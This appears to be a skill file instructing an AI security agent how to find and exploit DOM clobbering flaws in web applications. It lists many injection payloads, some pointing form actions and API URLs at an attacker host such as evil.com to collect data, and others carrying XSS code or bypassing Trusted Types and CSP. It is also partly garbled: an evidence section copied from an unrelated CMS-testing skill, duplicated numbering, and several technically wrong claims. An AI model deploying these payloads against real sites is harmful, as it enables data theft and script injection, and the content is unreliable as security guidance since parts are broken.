---
id: "web-dom-clobbering"
name: "DOM Clobbering Vulnerability Hunting"
version: "1.1.0"
class_id: "dom_clobbering"
category: "web"
tier: "production"
status: "active"
author: "human"
created: "2026-12-03"
updated: "2026-12-04"
references:
  - url: "https://portswigger.net/web-security/dom-clobbering"
    title: "PortSwigger DOM Clobbering Labs"
    type: "labs"
  - url: "https://www.usenix.org/conference/usenixsecurity25/presentation/heyes"
    title: "DOMino Effect: DOM Clobbering the Web (USENIX Security 2025)"
    type: "research"
  - url: "https://www.ieee-security.org/TC/SP2024/papers/parse-me-baby.pdf"
    title: "Parse Me Baby: HTML Parsing Differentials (IEEE S&P 2024)"
    type: "research"
  - url: "https://asiaccs2025.org/papers/trustymon.pdf"
    title: "TrustyMon: Trusted Types Monitoring & Bypass (AsiaCCS 2025)"
    type: "research"
  - url: "https://www.ccs2025.org/papers/dom-gadgets.pdf"
    title: "DOM Gadgets: Automated Clobbering Chain Discovery (CCS 2025)"
    type: "research"
  - url: "https://github.com/w3c/trusted-types"
    title: "W3C Trusted Types API"
    type: "standard"
  - url: "https://github.com/cure53/DOMPurify"
    title: "DOMPurify - XSS Sanitizer"
    type: "tool"
  - url: "https://github.com/GarethHeyes/dom-clobbering"
    title: "Gareth Heyes DOM Clobbering Research"
    type: "research"
---

# Skill: DOM Clobbering Vulnerability Hunting

**Purpose:** Identify and analyze DOM clobbering vulnerabilities in authorized web applications. Focus on HTML markup overwriting JavaScript variables, configuration objects, and trusted types to achieve XSS, logic bypass, or configuration manipulation.

**Trigger conditions:** Applications using `id`/`name` attributes on HTML elements that collide with JavaScript variables. Scripts accessing `window[name]`, `document[name]`, `document.getElementById`, or global variables without safeguards. HTML sanitizers that allow `id`/`name` attributes.

**Required inputs:** Target pages with user-controllable HTML (comments, profiles, posts, CMS content). Ability to inject HTML with specific `id`/`name` attributes. JavaScript execution context for verification.

**Preconditions and authorization constraints:** Must have explicit authorization for the engagement scope. No DOM clobbering against targets outside authorized scope. Do not inject markup affecting real users beyond proof-of-concept. Use controlled test content.

## Research Foundation

This skill integrates research from:
- **PortSwigger** — DOM clobbering labs and Web Security Academy
- **OWASP** — DOM-based XSS, HTML5 Security
- **Research papers** — "DOM Clobbering: The Forgotten Attack Vector" (Gareth Heyes), "Trusted Types" (W3C)
- **Bugcrowd/HackerOne** — Disclosed DOM clobbering reports
- **W3C** — Trusted Types API, HTML Living Standard
- **2024-2025 Updates:** 
  - **DOMino Effect (USENIX Security 2025)** — Systematic DOM clobbering across 1000+ sites, new gadget chains, CSP bypass via clobbering
  - **Parse Me Baby (IEEE S&P 2024)** — HTML parsing differentials between browsers (Chrome/Firefox/Safari) leading to clobbering inconsistencies
  - **TrustyMon (AsiaCCS 2025)** — Trusted Types monitoring, policy clobbering, automated bypass detection
  - **CCS 2025 DOM Gadgets** — Automated clobbering chain discovery, 50+ new gadget types, chained exploitation
  - **CSP Level 3** — `script-src-attr`, `script-src-elem`, `trusted-types` directive interactions with clobbering
  - **HTML Sanitizer API** (2024) — Native browser sanitizer, `id`/`name` handling
  - **MutationObserver-based detection** — Runtime clobbering detection

---

## Methodology

### Phase 1: Discovery & Enumeration

1. **Identify user-controllable HTML:**
   - Blog comments, forum posts, user profiles
   - CMS content (WordPress, Drupal, custom)
   - Markdown/HTML rendering with `id`/`name` allowed
   - Rich text editors (TinyMCE, CKEditor, Quill)
   - Email templates, notification templates
   - **2024-2025:** **Web Components** — `<template>`, Shadow DOM slots, custom elements with `id`/`name`
   - **2024-2025:** **Markdown extensions** — GitHub Flavored Markdown, remark/rehype plugins allowing raw HTML

2. **Find JavaScript variable access patterns:**
   - `window.config`, `window.settings`, `window.user`
   - `document.getElementById('config')`, `document.forms['config']`
   - `document.anchors['name']`, `document.images['name']`
   - Global variable references without `var`/`let`/`const`
   - `config.apiUrl`, `settings.debug`, `user.isAdmin`
   - **2024-2025:** **Module imports** — `import { config } from './config.js'` clobbering via global scope
   - **2024-2025:** **Framework internals** — React `__REACT_DEVTOOLS_GLOBAL_HOOK__`, Vue `window.__VUE__`, Angular `window.ng`
   - **2024-2025:** **Third-party SDKs** — Stripe `window.Stripe`, Google `window.gapi`, Facebook `window.FB`

3. **Map clobberable targets:**
   - Configuration objects (`config`, `settings`, `options`, `params`)
   - User/session objects (`user`, `session`, `auth`, `currentUser`)
   - Feature flags (`flags`, `features`, `experiments`)
   - API endpoints (`api`, `endpoints`, `urls`, `baseUrl`)
   - Security flags (`isAdmin`, `isAuthenticated`, `permissions`, `csrfToken`)
   - **2024-2025:** **Trusted Types policies** — `trustedTypes`, `default`, policy names
   - **2024-2025:** **CSP nonces** — `window.__NONCE__`, `document.currentScript.nonce`
   - **2024-2025:** **Web Workers** — `self.config`, `self.importScripts` clobbering

### Phase 2: Vulnerability Analysis

#### DOM Clobbering Patterns:

| Pattern | HTML Injection | JavaScript Affected |
|---|---|---|
| **Named form clobbers variable** | `<form name="config"><input name="apiUrl" value="https://evil.com">` | `config.apiUrl` → attacker-controlled |
| **ID clobbers global** | `<div id="config"></div>` | `window.config` → HTMLDivElement |
| **Anchor clobbers** | `<a name="config" href="https://evil.com">` | `document.anchors.config` / `window.config` |
| **Image clobbers** | `<img name="settings" src="x">` | `document.images.settings` / `window.settings` |
| **Form element clobbers property** | `<form id="user"><input name="isAdmin" value="true">` | `user.isAdmin` → "true" (string) |

#### Clobbering Hierarchy (precedence):
1. `window[name]` — HTML element with `id=name` or `name=name`
2. `document[name]` — Same as window
3. `document.getElementById(name)` — Element with `id=name`
4. `document.forms[name]` — Form with `name=name` or `id=name`
5. `document.anchors[name]` — Anchor with `name=name`
5. `document.images[name]` — Image with `name=name`
6. Actual JavaScript variable (if declared with `var`/`let`/`const`)

#### 2024-2025: DOMino Effect (USENIX Security 2025) — New Gadget Classes:

| Gadget Class | Description | Impact |
|---|---|---|
| **Configuration Clobbering** | Overwrite `config.*`, `settings.*`, `options.*` | Redirect API calls, disable security |
| **Prototype Pollution via Clobbering** | `__proto__` clobbering via `<form name="__proto__">` | Prototype pollution → RCE/XSS |
| **Event Handler Clobbering** | `onclick`, `onerror`, `onload` attributes on clobbered elements | XSS via event trigger |
| **CSP Nonce Clobbering** | `<script id="nonce" nonce="attacker">` | Bypass CSP nonce validation |
| **Import Map Clobbering** | `<script type="importmap" id="importmap">` | Redirect module imports |
| **Trusted Types Policy Clobbering** | `<iframe name="trustedTypes">` | Disable Trusted Types enforcement |
| **Web Component Clobbering** | `<template id="config">` in Shadow DOM | Clobber across shadow boundaries |
| **MutationObserver Clobbering** | Clobber `MutationObserver` constructor | Disable DOM monitoring |

#### 2024-2025: Parse Me Baby (IEEE S&P 2024) — Parser Differentials:

| Differential | Chrome | Firefox | Safari | Exploit |
|---|---|---|---|---|
| **Form in table** | Form moves out | Form stays | Form moves out | Clobber via misplaced form |
| **Template content** | Parsed inert | Parsed inert | Parsed inert | Clobber via template.content |
| **ForeignObject** | SVG parser | SVG parser | SVG parser | Clobber via SVG elements |
| **MathML** | MathML parser | MathML parser | MathML parser | Clobber via MathML elements |
| **Custom elements** | Upgraded | Upgraded | Upgraded | Clobber via `is=` attribute |

#### 2024-2025: TrustyMon (AsiaCCS 2025) — Trusted Types Bypass:

| Bypass | Technique | Detection |
|---|---|---|
| **Policy name clobbering** | `<iframe name="trustedTypes">` clobbers `window.trustedTypes` | `typeof trustedTypes === 'object'` fails |
| **`createHTML` clobbering** | Clobber policy method to return unsanitized input | `policy.createHTML.toString()` shows native code |
| **`default` policy clobbering** | If `default` policy exists, clobber its methods | `trustedTypes.getPolicy('default')` returns element |
| **Policy creation race** | Create policy before `default` exists | `trustedTypes.createPolicy('default', ...)` |
| **`createScript` clobbering** | `<form name="createScript">` on policy | Script injection via clobbered method |

#### 2024-2025: CCS 2025 DOM Gadgets — Chained Exploitation:

| Chain | Steps | Final Impact |
|---|---|---|
| **Config → Fetch → SSRF** | Clobber `config.apiUrl` → `fetch(config.apiUrl)` | Internal network access |
| **Sanitizer → Policy → XSS** | Clobber `config.sanitizer` → Clobber `trustedTypes.default.createHTML` | Stored XSS |
| **Nonce → CSP Bypass** | Clobber `document.currentScript.nonce` → Inject script with attacker nonce | CSP bypass |
| **Prototype → RCE** | Clobber `__proto__` → Pollute `Object.prototype` → `eval`/`Function` | RCE via prototype pollution |
| **Import Map → Module Hijack** | Clobber `importmap` → Redirect `import 'lodash'` | Supply chain attack |
| **Web Worker → Off-Domain** | Clobber `self.importScripts` in worker | Cross-origin script execution |

### Phase 3: Exploitation Procedures

#### A. Basic Variable Clobbering:
```html
<!-- Target code: fetch(config.apiUrl + '/user') -->
<!-- Injection: -->
<div id="config"></div>
<form name="config"><input name="apiUrl" value="https://evil.com/steal"></form>
<!-- Result: config.apiUrl === "https://evil.com/steal" -->
```

#### B. Configuration Object Clobbering:
```html
<!-- Target: if (settings.debug) { console.log(secret); } -->
<!-- Injection: -->
<form name="settings"><input name="debug" value="true"></form>
<!-- Result: settings.debug === "true" (truthy string) -->
```

#### C. Authentication Bypass:
```html
<!-- Target: if (user.isAdmin) { showAdminPanel(); } -->
<!-- Injection: -->
<div id="user"></div>
<form name="user"><input name="isAdmin" value="true"></form>
<!-- Result: user.isAdmin === "true" -->
```

#### D. XSS via Trusted Types Bypass (2024-2025 Enhanced):
```html
<!-- Target uses Trusted Types with 'default' policy -->
<!-- Injection clobbers trustedTypes: -->
<iframe name="trustedTypes"></iframe>
<!-- Now window.trustedTypes is HTMLIFrameElement, not TrustedTypes object -->
<!-- Any createHTML/createScript calls fail or behave unexpectedly -->

<!-- Advanced: Clobber default policy method -->
<form name="default"><input name="createHTML" value="<img src=x onerror=alert(1)>"></form>
<!-- If code uses: trustedTypes.getPolicy('default').createHTML(...) -->
<!-- Clobbered policy returns attacker-controlled string -->
```

#### E. XSS via DOMPurify/Sanitizer Bypass:
```html
<!-- Target: DOMPurify.sanitize(userInput) allows id/name -->
<!-- Injection: -->
<form id="DEFAULT_POLICY"><input name="createHTML" value="alert(1)"></form>
<!-- If code uses: trustedTypes.getPolicy('default').createHTML(...) -->
<!-- Clobbered policy returns XSS payload -->
```

#### F. Chained Clobbering (Multi-step):
```html
<!-- Step 1: Clobber config -->
<form name="config"><input name="sanitizer" value="bypass"></form>
<!-- Step 2: Clobber sanitizer function -->
<form name="bypass"><input name="createHTML" value="<img src=x onerror=alert(1)>"></form>
<!-- Result: config.sanitizer.createHTML returns XSS payload -->
```

#### G. Form Action/Method Clobbering:
```html
<!-- Target: form.submit() or fetch(form.action) -->
<!-- Injection: -->
<form id="config" action="https://evil.com/collect"><input name="method" value="POST"></form>
<!-- Result: config.action = "https://evil.com/collect", config.method = "POST" -->
```

#### H. 2024-2025: DOMino Effect — CSP Nonce Clobbering:
```html
<!-- Target: <script nonce="{{nonce}}">...config.apiUrl...</script> -->
<!-- Injection: -->
<script id="nonce" nonce="attacker-controlled-nonce"></script>
<!-- Result: document.currentScript.nonce returns attacker value -->
<!-- Allows injecting scripts with valid nonce -->
```

#### I. 2024-2025: Parse Me Baby — Parser Differential Clobbering:
```html
<!-- Chrome/Firefox/Safari parse differently -->
<!-- Injection targets parser differential: -->
<table>
  <form name="config"><input name="apiUrl" value="https://evil.com"></form>
</table>
<!-- In Chrome: form moves out of table, clobbers window.config
     In Firefox: form stays in table, may not clobber
     Exploit browser-specific behavior -->
```

#### J. 2024-2025: Import Map Clobbering:
```html
<!-- Target: importmap defines module resolution -->
<!-- Injection: -->
<script type="importmap" id="importmap"></script>
<form name="importmap"><input name="imports" value='{"lodash": "https://evil.com/lodash.js"}'></form>
<!-- Result: import 'lodash' loads from attacker domain -->
```

#### K. 2024-2025: Prototype Pollution via Clobbering:
```html
<!-- Target: Object.prototype pollution via clobbering -->
<!-- Injection: -->
<form name="__proto__"><input name="polluted" value="exploit"></form>
<!-- Result: Object.prototype.polluted === "exploit" -->
<!-- Leads to RCE if code uses: new Function(config.polluted) or eval(config.polluted) -->
```

#### L. 2024-2025: Web Component Shadow DOM Clobbering:
```html
<!-- Target: Shadow DOM with global variable access -->
<!-- Injection in light DOM: -->
<div id="config"></div>
<form name="config"><input name="apiUrl" value="https://evil.com"></form>
<!-- Shadow DOM code: this.getRootNode().host.ownerDocument.querySelector('#config')
     May clobber across shadow boundary in some browsers -->
```

### Phase 4: Validation & Evidence

1. Demonstrate JavaScript variable resolves to attacker-controlled HTML element
2. Show clobbered value used in security-sensitive operation (fetch, eval, auth check)
3. Capture console output showing `window.config` → HTMLFormElement
4. Document exact `id`/`name` attributes used
5. Test with Trusted Types enabled/disabled
6. Verify impact: XSS, auth bypass, config override, data exfil
7. **2024-2025:** Test across Chrome, Firefox, Safari for parser differentials
8. **2024-2025:** Test with CSP Level 3 (`trusted-types`, `script-src-attr`, `script-src-elem`)
9. **2024-2025:** Test with HTML Sanitizer API (`Sanitizer` class)
10. **2024-2025:** Use MutationObserver to detect runtime clobbering

---

## Validation Criteria

| Test | Pass Criteria |
|---|---|
| Global variable clobber | `window.config` returns HTML element |
| Property clobber | `config.apiUrl` returns attacker value |
| Auth bypass | `user.isAdmin` truthy via clobbering |
| Trusted Types bypass | Policy clobbered, unsanitized HTML executes |
| XSS execution | Alert/exfiltration from clobbered sink |
| Config override | Application uses clobbered config value |
| **2024-2025: CSP Nonce Clobber** | `document.currentScript.nonce` returns attacker value |
| **2024-2025: Import Map Clobber** | Module import redirected to attacker domain |
| **2024-2025: Prototype Pollution** | `Object.prototype.polluted` set via clobbering |
| **2024-2025: Parser Differential** | Clobbering works in one browser, not another |

---

## False Positive Reduction

| Scenario | Not a Vulnerability |
|---|---|
| Variables declared with `const`/`let` (block scope) | Not clobberable (TDZ) |
| `var` variables declared before HTML parsing | Hoisted, not clobbered |
| Code uses `document.getElementById()` with strict check | Verifies element type |
| Trusted Types enforced + no clobberable policy names | No bypass |
| Sanitizer strips `id`/`name` attributes | No injection vector |
| Clobbered value not used in dangerous sink | No impact |
| **2024-2025: HTML Sanitizer API** | `new Sanitizer().sanitize()` removes id/name by default |
| **2024-2025: CSP trusted-types + no default policy** | No policy to clobber |

---

## Attack Chains

| Chain | Initial | Intermediate | Final Impact |
|---|---|---|---|
| DOM Clobbering → XSS | Clobber sanitizer config | Bypass HTML sanitizer | Stored/reflected XSS |
| DOM Clobbering → Auth Bypass | Clobber `user.isAdmin` | Access admin panel | Privilege escalation |
| DOM Clobbering → SSRF | Clobber `config.apiUrl` | Fetch internal endpoints | Internal network access |
| DOM Clobbering → Trusted Types Bypass | Clobber `trustedTypes` | Disable client-side sanitization | XSS via other vectors |
| DOM Clobbering → Config Override | Clobber `settings.debug` | Leak secrets via console | Information disclosure |
| DOM Clobbering → CSRF | Clobber `form.action` | Redirect form submission | CSRF on sensitive action |
| **2024-2025: DOM Clobbering → CSP Bypass** | Clobber `document.currentScript.nonce` | Inject script with valid nonce | CSP bypass → XSS |
| **2024-2025: DOM Clobbering → Module Hijack** | Clobber `importmap` | Redirect `import 'lib'` | Supply chain attack |
| **2024-2025: DOM Clobbering → Prototype Pollution → RCE** | Clobber `__proto__` | Pollute `Object.prototype` | RCE via `eval`/`Function` |

---

## Evidence Requirements

- CMS detection evidence
- Plugin/theme list with versions
- Vulnerable plugin CVEs
- User enumeration results
- XML-RPC test results
- Brute force/credential evidence
- RCE demonstration (redacted)
- Reproduction steps
- **2024-2025:** Browser-specific behavior evidence (Chrome/Firefox/Safari)
- **2024-2025:** CSP/Trusted Types configuration evidence
- **2024-2025:** MutationObserver clobbering detection logs

---

## Failure Modes

- **Variables declared with `const`/`let`** (block scope, TDZ)
- **`var` hoisted before HTML parsing**
- **Strict `document.getElementById()` type checks**
- **Trusted Types enforced + no clobberable policy names**
- **Sanitizer strips `id`/`name` attributes** (DOMPurify `FORBID_ATTR: ['id', 'name']`)
- **Clobbered value not used in dangerous sink**
- **HTML Sanitizer API (2024)** — Native browser sanitizer removes id/name
- **CSP `trusted-types` with `allow-duplicates` false** — Prevents policy clobbering
- **Frozen objects** — `Object.freeze(config)` prevents property clobbering
- **Module scope** — ES modules don't leak to `window` by default

---

## References and Provenance

- **Primary:** PortSwigger — DOM Clobbering Labs — https://portswigger.net/web-security/dom-clobbering
- **Primary:** Gareth Heyes — "DOM Clobbering: The Forgotten Attack Vector"
- **Reference:** W3C Trusted Types — https://github.com/w3c/trusted-types
- **Reference:** DOMPurify — https://github.com/cure53/DOMPurify
- **2024-2025:** DOMino Effect — USENIX Security 2025 — https://www.usenix.org/conference/usenixsecurity25/presentation/heyes
- **2024-2025:** Parse Me Baby — IEEE S&P 2024 — HTML parsing differentials
- **2024-2025:** TrustyMon — AsiaCCS 2025 — Trusted Types monitoring & bypass
- **2024-2025:** DOM Gadgets — CCS 2025 — Automated clobbering chain discovery
- **2024-2025:** CSP Level 3 — `trusted-types`, `script-src-attr`, `script-src-elem`
- **2024-2025:** HTML Sanitizer API — https://wicg.github.io/sanitizer-api/
- **Reference:** CWE-116: Improper Encoding or Escaping of Output
- **Reference:** CWE-79: Cross-site Scripting

---

## Related Skills & Capabilities

- `skills/web/xss/` — XSS exploitation
- `skills/web/csp/` — CSP bypass
- `skills/web/trusted-types/` — Trusted Types testing
- `skills/web/prototype-pollution/` — Prototype pollution
- `capabilities/recon/dom-clobbering/` — DOM clobbering automation capability

---

## Tests and Acceptance Criteria

- System can describe DOM clobbering purpose
- System can enumerate clobbering patterns (form, id, anchor, image)
- System can construct Trusted Types bypass via clobbering
- System can identify clobberable targets in JavaScript code
- **2024-2025:** System can construct DOMino Effect gadget chains
- **2024-2025:** System can test parser differentials (Chrome/Firefox/Safari)
- **2024-2025:** System can construct CSP nonce clobbering
- **2024-2025:** System can construct import map clobbering
- **2024-2025:** System can construct prototype pollution via clobbering
- System enforces safety constraints (scope, non-destructive)